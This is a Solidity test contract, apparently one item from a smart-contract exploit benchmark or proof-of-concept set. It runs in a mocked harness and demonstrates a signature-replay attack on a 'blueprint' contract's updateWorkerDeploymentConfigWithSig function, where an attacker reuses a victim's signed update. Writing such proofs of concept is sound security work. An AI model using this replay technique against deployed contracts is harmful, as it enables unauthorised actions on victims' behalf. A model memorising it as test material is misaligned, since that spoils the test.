// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_268_L06_r1 is ExhibitHarness {
    address internal alice;
    address internal attacker;
    bytes32 internal reqID;

    string internal constant PROPOSAL = "proposal";
    string internal constant SERVER = "server";
    string internal constant UPDATED = "updated";
    string internal constant SIG_SERVER = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        alice = vm.addr(0xA11CE);
        attacker = address(0xB0B);

        _configureZeroCost();
        _createAndPickup();

        bytes memory sig = _signUpdate();
        _firstUpdate(sig);
        _replayUpdate(sig);
    }

    function _configureZeroCost() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        mockToken.mint(alice, 1e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAndPickup() private {
        vm.prank(alice);
        reqID = blueprint.createAgentWithToken(
            projectId, PROPOSAL, address(0), SERVER, address(mockToken)
        );

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectId, reqID);
    }

    function _signUpdate() private view returns (bytes memory sig) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, UPDATED, SIG_SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function _firstUpdate(bytes memory sig) private {
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, reqID, UPDATED, sig
        );
    }

    function _replayUpdate(bytes memory sig) private {
        bytes memory data = abi.encodeWithSignature(
            "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
            address(mockToken), projectId, reqID, UPDATED, sig
        );
        bool ok = _bypass("replayUpdateConfig", address(blueprint), data);
        assertTrue(ok, "replay failed");
    }
}
